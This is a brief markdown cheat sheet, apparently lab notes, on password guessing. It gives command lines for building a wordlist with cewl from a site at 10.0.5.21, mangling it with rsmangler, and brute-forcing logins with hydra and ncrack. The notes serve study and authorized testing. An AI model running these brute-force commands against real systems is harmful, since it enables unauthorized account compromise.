## Password Guessing
### cewl
* Cewl http://10.0.5.21/bios/duane/ -d 0 -w duane.txt -v
### remangler
* Rsmangler -f (Password File) -y -y 1990 -pna 1-9 -m 9 -x 12 -o (File Output)
### Hydra
* hydra -l username -P filelocation 10.0.5.21 -t 4 http-get
### Medusa
### ncrack
* ncrack --user username -P filelocation -T 3 ipaddress:port
## Reflection
* [[ Reflection ]]